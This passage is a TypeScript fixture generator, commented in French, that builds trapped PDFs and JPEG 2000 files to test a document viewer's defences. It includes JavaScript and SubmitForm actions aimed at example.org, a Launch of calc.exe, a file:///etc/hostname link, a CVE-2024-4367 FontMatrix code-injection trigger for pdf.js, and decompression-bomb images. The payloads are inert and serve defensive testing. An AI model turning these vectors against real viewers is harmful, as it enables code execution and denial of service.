// Corpus piégé et fichiers d'essai de la visionneuse (D-96, tâche 17). Tout est produit ici, sans dépendance et
// sans binaire commité : les parcours E2E importent ces fonctions, et `pnpm exec tsx tools/compat/viewer/build.ts
// <dossier>` écrit les mêmes fichiers pour la grille manuelle (docs/compat/visionneuse.md).
//
// Les charges piégées sont inertes : au pire une ligne `NG-PIEGE` dans la console ou une demande vers
// `example.org`, qui ne prouvent qu'une chose, l'absence de blocage. Deux productions donnent les mêmes octets.
import { createCipheriv, createHash } from 'node:crypto';
import { mkdirSync, writeFileSync } from 'node:fs';
import { join } from 'node:path';
import { pathToFileURL } from 'node:url';
import { crc32, deflateSync } from 'node:zlib';

/** Hôte que désignent toutes les charges : réservé à la documentation (RFC 2606), jamais contacté. */
export const TRAP_HOST = 'https://example.org';

/**
 * Marqueur de toute charge qui s'exécuterait. Une boîte de dialogue ne suffit pas : sans `allow-modals`, le
 * navigateur ignore `alert()` sans le moindre événement.
 */
export const MARKER = 'NG-PIEGE';

const latin1 = (text: string) => Buffer.from(text, 'latin1');

/** Octets pseudo-aléatoires à graine fixe (flux AES-CTR) : incompressibles et reproductibles. */
const noise = (length: number, seed: string) =>
  createCipheriv('aes-128-ctr', createHash('md5').update(seed).digest(), Buffer.alloc(16)).update(
    Buffer.alloc(length),
  );

// --- PDF ---

/** Corps d'un objet : un dictionnaire, ou un flux (entrées du dictionnaire sans `/Length`, et octets). */
type PdfObject = string | { dict: string; data: Buffer };

interface PdfOptions {
  /** Entrées ajoutées au catalogue. */
  catalog?: string;
  /** Mot de passe d'ouverture : chiffrement standard, révision 3, RC4 128 bits. */
  password?: string;
}

/** Objets 1 (catalogue) et 2 (arbre des pages) posés ici ; `pages` et `objects` sont numérotés à partir de 3. */
function pdfDocument(pages: number[], objects: PdfObject[], options: PdfOptions = {}): Buffer {
  const all: PdfObject[] = [
    `<< /Type /Catalog /Pages 2 0 R ${options.catalog ?? ''} >>`,
    `<< /Type /Pages /Count ${String(pages.length)} /Kids [${pages.map((n) => `${String(n)} 0 R`).join(' ')}] >>`,
    ...objects,
  ];
  const id = createHash('md5').update('newgate-corpus').digest();
  let crypt: { key: Buffer; dict: string } | null = null;
  if (options.password !== undefined) crypt = encryption(options.password, id);

  const parts: Buffer[] = [latin1('%PDF-1.7\n%\xe2\xe3\xcf\xd3\n')];
  const offsets: number[] = [];
  let length = parts[0]?.length ?? 0;
  const push = (part: Buffer) => {
    parts.push(part);
    length += part.length;
  };
  const write = (number: number, body: PdfObject, encrypted: boolean) => {
    offsets[number] = length;
    push(latin1(`${String(number)} 0 obj\n`));
    if (typeof body === 'string') push(latin1(body));
    else {
      // Seuls les flux sont chiffrés : le document protégé n'a aucune chaîne.
      const data = encrypted && crypt ? rc4(objectKey(crypt.key, number), body.data) : body.data;
      push(latin1(`<< ${body.dict} /Length ${String(data.length)} >>\nstream\n`));
      push(data);
      push(latin1('\nendstream'));
    }
    push(latin1('\nendobj\n'));
  };
  all.forEach((body, i) => {
    write(i + 1, body, true);
  });
  if (crypt) write(all.length + 1, crypt.dict, false);

  const xref = length;
  const size = offsets.length;
  push(latin1(`xref\n0 ${String(size)}\n0000000000 65535 f \n`));
  for (let i = 1; i < size; i += 1) {
    push(latin1(`${String(offsets[i] ?? 0).padStart(10, '0')} 00000 n \n`));
  }
  const hex = id.toString('hex');
  push(
    latin1(
      `trailer\n<< /Size ${String(size)} /Root 1 0 R /ID [<${hex}> <${hex}>]` +
        `${crypt ? ` /Encrypt ${String(all.length + 1)} 0 R` : ''} >>\nstartxref\n${String(xref)}\n%%EOF\n`,
    ),
  );
  return Buffer.concat(parts);
}

// Algorithmes 2, 3, 5 et 1 de la norme (ISO 32000-1, 7.6).
const PADDING = Buffer.from(
  '28bf4e5e4e758a4164004e56fffa01082e2e00b6d0683e802f0ca9fe6453697a',
  'hex',
);
const md5 = (...data: Buffer[]) => createHash('md5').update(Buffer.concat(data)).digest();

function rc4(key: Buffer, data: Buffer): Buffer {
  const s = Uint8Array.from({ length: 256 }, (_, i) => i);
  const swap = (a: number, b: number) => {
    const t = s[a] ?? 0;
    s[a] = s[b] ?? 0;
    s[b] = t;
  };
  for (let i = 0, j = 0; i < 256; i += 1) {
    j = (j + (s[i] ?? 0) + (key[i % key.length] ?? 0)) & 255;
    swap(i, j);
  }
  const out = Buffer.alloc(data.length);
  for (let n = 0, i = 0, j = 0; n < data.length; n += 1) {
    i = (i + 1) & 255;
    j = (j + (s[i] ?? 0)) & 255;
    swap(i, j);
    out[n] = (data[n] ?? 0) ^ (s[((s[i] ?? 0) + (s[j] ?? 0)) & 255] ?? 0);
  }
  return out;
}

const xorKey = (key: Buffer, value: number) => Buffer.from(key.map((b) => b ^ value));
const rc4Rounds = (key: Buffer, data: Buffer) => {
  let out = data;
  for (let i = 0; i < 20; i += 1) out = rc4(xorKey(key, i), out);
  return out;
};

function encryption(password: string, id: Buffer): { key: Buffer; dict: string } {
  const padded = Buffer.concat([latin1(password), PADDING]).subarray(0, 32);
  let ownerKey = md5(padded);
  for (let i = 0; i < 50; i += 1) ownerKey = md5(ownerKey);
  const owner = rc4Rounds(ownerKey, padded);
  const permissions = Buffer.alloc(4);
  permissions.writeInt32LE(-4);
  let key = md5(padded, owner, permissions, id);
  for (let i = 0; i < 50; i += 1) key = md5(key);
  const user = Buffer.concat([rc4Rounds(key, md5(PADDING, id)), Buffer.alloc(16)]);
  return {
    key,
    dict:
      `<< /Filter /Standard /V 2 /R 3 /Length 128 /P -4 ` +
      `/O <${owner.toString('hex')}> /U <${user.toString('hex')}> >>`,
  };
}

function objectKey(key: Buffer, number: number): Buffer {
  const suffix = Buffer.alloc(5);
  suffix.writeUIntLE(number, 0, 3);
  return md5(key, suffix);
}

const HELVETICA = '<< /Type /Font /Subtype /Type1 /BaseFont /Helvetica >>';

const textStream = (lines: string[]): PdfObject => ({
  dict: '',
  data: latin1(
    lines.map((line, i) => `BT /F1 24 Tf 40 ${String(760 - i * 40)} Td (${line}) Tj ET`).join('\n'),
  ),
});

const pageDict = (contents: number, font: number, extra = '') =>
  `<< /Type /Page /Parent 2 0 R /MediaBox [0 0 595 842] /Contents ${String(contents)} 0 R ` +
  `/Resources << /Font << /F1 ${String(font)} 0 R >> >> ${extra} >>`;

interface OnePage extends PdfOptions {
  lines: string[];
  /** Entrées ajoutées à la page (`/Annots`, `/AA`). */
  page?: string;
  font?: string;
  /** Objets numérotés à partir de 6. */
  extra?: PdfObject[];
}

function onePagePdf({ lines, page, font, extra = [], ...options }: OnePage): Buffer {
  return pdfDocument(
    [3],
    [pageDict(4, 5, page), textStream(lines), font ?? HELVETICA, ...extra],
    options,
  );
}

/** Texte de la page `n` de `twelvePagesPdf` et de `largePdf`. */
export const pageText = (n: number) => `Page ${String(n)} du corpus`;

export function twelvePagesPdf(): Buffer {
  const count = 12;
  const font = 3 + count * 2;
  const objects: PdfObject[] = [];
  for (let n = 1; n <= count; n += 1) {
    objects.push(pageDict(objects.length + 4, font), textStream([pageText(n)]));
  }
  objects.push(HELVETICA);
  return pdfDocument(
    Array.from({ length: count }, (_, i) => 3 + i * 2),
    objects,
  );
}

/**
 * Au moins 50 Mio : les pages 2 à 11 portent chacune une image de bruit non compressée. Les dictionnaires des
 * pages sont en tête et les images ensuite : ouvrir le document et dessiner la page 1 ne demande que le début et
 * la fin du fichier (pdf.js lit tous les dictionnaires jusqu'à la dernière page avant de l'ouvrir). `side` : côté
 * des images, à réduire pour un parcours qui n'a besoin que de quelques Mio.
 */
export function largePdf(side = 1330): Buffer {
  const count = 12;
  const font = 3;
  const contents = 4 + count;
  const image = contents + count;
  const illustrated = (n: number) => n > 1 && n < count;
  const numbers = Array.from({ length: count }, (_, i) => i + 1);
  return pdfDocument(
    numbers.map((n) => 3 + n),
    [
      HELVETICA,
      ...numbers.map((n) => {
        const page = pageDict(contents + n - 1, font);
        if (!illustrated(n)) return page;
        const xobject = `/XObject << /Im ${String(image + n - 2)} 0 R >>`;
        return page.replace('/Resources << ', `/Resources << ${xobject} `);
      }),
      ...numbers.map((n) => ({
        dict: '',
        data: latin1(
          (illustrated(n) ? 'q 515 0 0 515 40 100 cm /Im Do Q ' : '') +
            `BT /F1 24 Tf 40 760 Td (${pageText(n)}) Tj ET`,
        ),
      })),
      ...numbers.filter(illustrated).map((n) => ({
        dict:
          `/Type /XObject /Subtype /Image /Width ${String(side)} /Height ${String(side)} ` +
          '/ColorSpace /DeviceRGB /BitsPerComponent 8',
        data: noise(side * side * 3, `page ${String(n)}`),
      })),
    ],
  );
}

export const PDF_PASSWORD = 'sesame';

export function protectedPdf(): Buffer {
  return onePagePdf({ lines: ['Document protege'], password: PDF_PASSWORD });
}

/** JavaScript à l'ouverture, au niveau du document et de la page. */
export function javaScriptPdf(): Buffer {
  const script = `console.println\\('${MARKER} js'\\); app.alert\\('${MARKER} js'\\); app.launchURL\\('${TRAP_HOST}/js', true\\); this.submitForm\\('${TRAP_HOST}/js-submit'\\);`;
  return onePagePdf({
    lines: ['Piege : JavaScript'],
    catalog: `/OpenAction 6 0 R /Names << /JavaScript << /Names [(a) 6 0 R] >> >>`,
    page: '/AA << /O 6 0 R >>',
    extra: [`<< /Type /Action /S /JavaScript /JS (${script}) >>`],
  });
}

export function launchPdf(): Buffer {
  return onePagePdf({
    lines: ['Piege : Launch'],
    catalog: '/OpenAction << /Type /Action /S /Launch /F (calc.exe) /NewWindow true >>',
    page: `/AA << /O << /S /Launch /F (${TRAP_HOST}/launch) >> >>`,
  });
}

/**
 * Les liens de `uriPdf`, de haut en bas. Seuls `https` et `mailto` doivent mener quelque part : pdf.js laisse
 * passer `ftp` et `tel` (la page les désarme), et ne fait aucun lien de `javascript` ni de `file`.
 */
export const LINKS = {
  web: `${TRAP_HOST}/lien`,
  mail: 'mailto:personne@example.org',
  ftp: 'ftp://example.org/fichier',
  phone: 'tel:+33199000000',
  script: `javascript:console.log('${MARKER} lien')`,
  file: 'file:///etc/hostname',
} as const;

/** `/URI` automatique (ouverture et page), puis des liens qui ne doivent agir qu'au clic, s'ils agissent. */
export function uriPdf(): Buffer {
  const action = (uri: string) =>
    `<< /Type /Action /S /URI /URI (${uri.replaceAll(/[()]/g, '\\$&')}) >>`;
  const link = (uri: string, i: number) =>
    `<< /Type /Annot /Subtype /Link /Rect [40 ${String(690 - i * 60)} 400 ${String(730 - i * 60)}] ` +
    `/Border [0 0 1] /A ${action(uri)} >>`;
  const uris = Object.values(LINKS);
  return onePagePdf({
    lines: ['Piege : URI'],
    catalog: `/OpenAction ${action(`${TRAP_HOST}/auto`)}`,
    page:
      `/AA << /O ${action(`${TRAP_HOST}/auto-page`)} >> ` +
      `/Annots [${uris.map((_, i) => `${String(6 + i)} 0 R`).join(' ')}]`,
    extra: uris.map(link),
  });
}

/** Formulaire envoyé à l'ouverture. */
export function submitFormPdf(): Buffer {
  const submit = `<< /Type /Action /S /SubmitForm /F << /FS /URL /F (${TRAP_HOST}/submit) >> /Flags 4 >>`;
  return onePagePdf({
    lines: ['Piege : SubmitForm'],
    catalog: `/OpenAction ${submit} /AcroForm << /Fields [6 0 R] >>`,
    page: `/AA << /O ${submit} >> /Annots [6 0 R]`,
    extra: [
      '<< /Type /Annot /Subtype /Widget /FT /Tx /T (secret) /V (valeur) /Rect [40 640 300 670] /P 3 0 R >>',
    ],
  });
}

/** Fichier incorporé, dans l'arbre des noms et en annotation de pièce jointe. */
export function attachmentPdf(): Buffer {
  return onePagePdf({
    lines: ['Piege : fichier incorpore'],
    catalog: '/Names << /EmbeddedFiles << /Names [(piege.html) 6 0 R] >> >>',
    page: '/Annots [8 0 R]',
    extra: [
      '<< /Type /Filespec /F (piege.html) /EF << /F 7 0 R >> >>',
      {
        dict: '/Type /EmbeddedFile /Subtype /text#2Fhtml',
        data: latin1(`<script>console.log('${MARKER} jointe')</script>`),
      },
      '<< /Type /Annot /Subtype /FileAttachment /Rect [40 640 70 670] /FS 6 0 R >>',
    ],
  });
}

/** Actions vers un autre document (`/GoToR`) ou un document joint (`/GoToE`), à l'ouverture et sur des liens. */
export function gotoPdf(): Buffer {
  const remote = (file: string) => `<< /Type /Action /S /GoToR /F (${file}) /D [0 /Fit] >>`;
  const embedded = '<< /Type /Action /S /GoToE /D [0 /Fit] /T << /R /C /N (joint.pdf) >> >>';
  const link = (action: string, i: number) =>
    `<< /Type /Annot /Subtype /Link /Rect [40 ${String(690 - i * 60)} 400 ${String(730 - i * 60)}] ` +
    `/Border [0 0 1] /A ${action} >>`;
  const actions = [remote(`${TRAP_HOST}/gotor.pdf`), remote('autre.pdf'), embedded];
  return onePagePdf({
    lines: ['Piege : GoTo'],
    catalog:
      `/OpenAction ${remote(`${TRAP_HOST}/auto-gotor.pdf`)} ` +
      '/Names << /EmbeddedFiles << /Names [(joint.pdf) 9 0 R] >> >>',
    page: `/AA << /O ${embedded} >> /Annots [6 0 R 7 0 R 8 0 R]`,
    extra: [
      ...actions.map(link),
      '<< /Type /Filespec /F (joint.pdf) /EF << /F 10 0 R >> >>',
      { dict: '/Type /EmbeddedFile', data: twelvePagesPdf() },
    ],
  });
}

// --- Police Type 1 (Adobe Type 1 Font Format) ---

/** Chiffre comme `eexec` (clé 55665) et les `CharStrings` (clé 4330), avec quatre octets de tête. */
function type1Encrypt(data: Buffer, key: number): Buffer {
  let r = key;
  return Buffer.from(
    Buffer.concat([Buffer.alloc(4), data]).map((plain) => {
      const cipher = plain ^ (r >> 8);
      r = ((cipher + r) * 52845 + 22719) & 0xffff;
      return cipher;
    }),
  );
}

/** Police d'un seul glyphe, un carré sous le nom `A`, sans `/FontMatrix`. */
function type1Font(): { data: Buffer; length1: number; length2: number } {
  // Nombres d'une chaîne de glyphe : un octet de -107 à 107, deux de 108 à 1131.
  const num = (v: number) => (v <= 107 ? [v + 139] : [((v - 108) >> 8) + 247, (v - 108) & 255]);
  const [hsbw, rmoveto, hlineto, vlineto, closepath, endchar] = [13, 21, 6, 7, 9, 14];
  const start = [...num(0), ...num(500), hsbw];
  const square = [...num(50), ...num(0), rmoveto, ...num(400), hlineto, ...num(600), vlineto];
  const glyph = (name: string, code: number[]) => {
    const secret = type1Encrypt(Buffer.from(code), 4330);
    return Buffer.concat([
      latin1(`/${name} ${String(secret.length)} RD `),
      secret,
      latin1(' ND\n'),
    ]);
  };
  const clear = latin1(
    '%!PS-AdobeFont-1.0\n12 dict begin\n/FontName /NgTrap def\n/PaintType 0 def\n/FontType 1 def\n' +
      '/Encoding StandardEncoding def\ncurrentdict end\ncurrentfile eexec\n',
  );
  const hidden = type1Encrypt(
    Buffer.concat([
      latin1(
        'dup /Private 8 dict dup begin\n/RD {string currentfile exch readstring pop} executeonly def\n' +
          '/ND {noaccess def} executeonly def\n/NP {noaccess put} executeonly def\n/lenIV 4 def\n' +
          '2 index /CharStrings 2 dict dup begin\n',
      ),
      glyph('.notdef', [...start, endchar]),
      glyph('A', [...start, ...square, ...num(0), ...num(0), rmoveto, closepath, endchar]),
      latin1(
        'end\nend\nreadonly put\nnoaccess put\ndup /FontName get exch definefont pop\n' +
          'mark currentfile closefile\n',
      ),
    ]),
    55665,
  );
  return { data: Buffer.concat([clear, hidden]), length1: clear.length, length2: hidden.length };
}

/**
 * CVE-2024-4367 : une chaîne dans `/FontMatrix`, évaluée comme du code par pdf.js avant 4.2.67. La matrice du
 * PDF n'est retenue que si la police incorporée n'en déclare aucune (Type 1 ; la matrice d'un CFF l'écrase),
 * et n'est évaluée que si les glyphes sont tracés (`4 Tr`). Contrôle positif : README.md.
 */
export function fontMatrixPdf(): Buffer {
  const font = type1Font();
  const page = pageDict(4, 5).replace('/Font << ', '/Font << /F2 6 0 R ');
  const content = textStream(['Piege : police']) as { data: Buffer };
  return pdfDocument(
    [3],
    [
      page,
      {
        dict: '',
        data: Buffer.concat([content.data, latin1('\nBT /F2 48 Tf 4 Tr 40 600 Td (AAAA) Tj ET')]),
      },
      HELVETICA,
      '<< /Type /Font /Subtype /Type1 /BaseFont /NgTrap /FirstChar 65 /LastChar 65 /Widths [500] ' +
        '/FontDescriptor 7 0 R ' +
        `/FontMatrix [1 0 0 1 0 (0\\); console.log\\('${MARKER} police')] >>`,
      '<< /Type /FontDescriptor /FontName /NgTrap /Flags 32 /FontBBox [0 0 500 700] /ItalicAngle 0 ' +
        '/Ascent 700 /Descent 0 /CapHeight 700 /StemV 80 /FontFile 8 0 R >>',
      {
        dict: `/Length1 ${String(font.length1)} /Length2 ${String(font.length2)} /Length3 0`,
        data: font.data,
      },
    ],
  );
}

/** Image JPEG 2000 (64 × 64, rouge sur bleu), encodée une fois avec OpenJPEG 2.5.4. */
export function jpeg2000Image(): Buffer {
  return Buffer.from(
    'AAAADGpQICANCocKAAAAFGZ0eXBqcDIgAAAAAGpwMiAAAAAtanAyaAAAABZpaGRyAAAAQAAAAEAAAwcHAAAAAAAPY29scgEAAAAAABAAAAFVanAyY/9P/1EALwAAAAAAQAAAAEAAAAAAAAAAAAAAAEAAAABAAAAAAAAAAAAAAwcBAQcBAQcBAf9SAAwAAAABAAUEBAAB/1wAE0BASEhQSEhQSEhQSEhQSEhQ/2QAJQABQ3JlYXRlZCBieSBPcGVuSlBFRyB2ZXJzaW9uIDIuNS40/5AACgAAAAAAzgAB/5PPtBQDkZjad9+AEAiQ34AoBqAnq5+j7QUAAHxKmX+Ao+0FAAmmQLSHo+0IAA8mgDgO+ERzgKPtCAAMdng4DvhEc6PtDgADhMf3DAIto+RQgXKVH4Cj7Q4AANS/9wwCLaPkUIFylXej7RMAZq5Eynt7dSFeEhB8UDAtMKqIP4Cj7RMAZ2qq5T29upCvCQg+KBgWoFVXB6PtEQDENkqeiYPcyoAAGEhKe1Iwj4Cj7REAxDDqjomD3MqAABhISntSMI//2Q==',
    'base64',
  );
}

/** La même image dans une page de PDF (`/JPXDecode`), agrandie à 400 points. */
export function jpeg2000Pdf(): Buffer {
  return pdfDocument(
    [3],
    [
      pageDict(4, 5).replace('/Resources << ', '/Resources << /XObject << /Im 6 0 R >> '),
      { dict: '', data: latin1('q 400 0 0 400 100 200 cm /Im Do Q') },
      HELVETICA,
      {
        dict: '/Type /XObject /Subtype /Image /Width 64 /Height 64 /Filter /JPXDecode',
        data: jpeg2000Image(),
      },
    ],
  );
}

/** Une tuile rouge de 2048 × 2048 (220 octets avec son en-tête), encodée une fois avec OpenJPEG 2.5.4. */
const JPX_TILE =
  '/0//UQAvAAAAAAgAAAAIAAAAAAAAAAAAAAAIAAAACAAAAAAAAAAAAAADBwEBBwEBBwEB/1IADAAAAAEABQQEAAH/XAATQEBISFBISFBISFBISFBISFD/ZAAlAAFDcmVhdGVkIGJ5IE9wZW5KUEVHIHZlcnNpb24gMi41LjT/kAAKAAAAAABdAAH/k8+0jBQAXK//f+mJXsQOAAAAAAAAAwkJf/xB8AAAAAAAAAYSEv9/34BQEVBUr/9/6Ylgf9+AUBFQVK//f+mJYH+AgICAgICAgICAgICAgID/2Q==';
const JPX_GRID = 30;
const JPX_SIDE = JPX_GRID * 2048;

/** Cette tuile répétée `grid` × `grid` fois : un flux JPEG 2000 rouge de côté `grid` × 2048. */
export function tiledJpeg2000(grid: number): Buffer {
  const code = Buffer.from(JPX_TILE, 'base64');
  const sot = code.indexOf(Buffer.from([0xff, 0x90]));
  const header = Buffer.from(code.subarray(0, sot));
  const siz = header.indexOf(Buffer.from([0xff, 0x51]));
  header.writeUInt32BE(grid * 2048, siz + 6);
  header.writeUInt32BE(grid * 2048, siz + 10);
  // Sans la marque de fin (`FFD9`), et avec le numéro de chaque tuile (`Isot`).
  const tiles = Array.from({ length: grid * grid }, (_, i) => {
    const tile = Buffer.from(code.subarray(sot, -2));
    tile.writeUInt16BE(i, 4);
    return tile;
  });
  return Buffer.concat([header, ...tiles, Buffer.from([0xff, 0xd9])]);
}

/** JPEG 2000 démesuré : la même tuile répétée 900 fois, soit 61 440 × 61 440 pixels en 84 Kio. */
export const jpeg2000BombImage = (): Buffer => tiledJpeg2000(JPX_GRID);

/** Une image, une page : `q largeur 0 0 hauteur x y cm /Nom Do Q`. */
interface Placed {
  name: string;
  object: PdfObject;
  at: [number, number, number, number];
}

/** Un PDF fait d'images : une liste par page. `masks` suit les pages et se désigne par `maskNumber`. */
function imagePdf(pages: Placed[][], masks: PdfObject[] = []): Buffer {
  const objects: PdfObject[] = [...masks];
  const numbers: number[] = [];
  // Les objets libres commencent à 3 (1 : catalogue, 2 : arbre des pages).
  const add = (object: PdfObject) => objects.push(object) + 2;
  for (const images of pages) {
    const refs = images.map((i) => `/${i.name} ${String(add(i.object))} 0 R`).join(' ');
    const draw = images.map(({ name, at: [width, height, x, y] }) =>
      [`q`, width, 0, 0, height, x, y, `cm /${name} Do Q`].join(' '),
    );
    const contents = add({ dict: '', data: latin1(draw.join('\n')) });
    numbers.push(
      add(
        `<< /Type /Page /Parent 2 0 R /MediaBox [0 0 595 842] /Contents ${String(contents)} 0 R ` +
          `/Resources << /XObject << ${refs} >> >> >>`,
      ),
    );
  }
  return pdfDocument(numbers, objects);
}

/** Cette image dans une page de PDF (AV87). */
export function jpeg2000BombPdf(): Buffer {
  return imagePdf([
    [{ name: 'Im', object: jpx(JPX_SIDE, jpeg2000BombImage()), at: [400, 400, 100, 200] }],
  ]);
}

const jpx = (side: number, data: Buffer): PdfObject => ({
  dict: `/Type /XObject /Subtype /Image /Width ${String(side)} /Height ${String(side)} /Filter /JPXDecode`,
  data,
});

/** 8 192 × 8 192 pixels (67 Mpx) annoncés 64 × 64 par le dictionnaire : pdf.js ne compare que celui-ci. */
export function lyingJpeg2000Pdf(): Buffer {
  return imagePdf([[{ name: 'Im', object: jpx(64, tiledJpeg2000(4)), at: [400, 400, 100, 200] }]]);
}

/** La même, en masque (`/SMask`) d'une petite image : pdf.js ne compare jamais un masque. */
export function maskJpeg2000Pdf(): Buffer {
  const mask: PdfObject = {
    dict: '/Type /XObject /Subtype /Image /Width 64 /Height 64 /ColorSpace /DeviceGray /BitsPerComponent 8 /Filter /JPXDecode',
    data: tiledJpeg2000(4),
  };
  // Le masque est le premier objet libre : 3.
  const image: PdfObject = {
    dict: '/Type /XObject /Subtype /Image /Width 64 /Height 64 /ColorSpace /DeviceRGB /BitsPerComponent 8 /SMask 3 0 R /Filter /FlateDecode',
    data: deflateSync(Buffer.alloc(64 * 64 * 3)),
  };
  return imagePdf([[{ name: 'Im', object: image, at: [400, 400, 100, 200] }]], [mask]);
}

/** Quatre images de 37,7 Mpx, chacune sous le seuil, sur la même page. */
export function fourJpeg2000Pdf(): Buffer {
  const places: Placed['at'][] = [
    [250, 250, 30, 500],
    [250, 250, 310, 500],
    [250, 250, 30, 200],
    [250, 250, 310, 200],
  ];
  const data = tiledJpeg2000(3);
  return imagePdf([
    places.map((at, i) => ({ name: `Im${String(i)}`, object: jpx(6144, data), at })),
  ]);
}

/** Une page de 2 480 × 3 508 pixels (A4 à 300 ppp), blanche avec un pavé noir, encodée avec OpenJPEG. */
const BOOK_PAGE =
  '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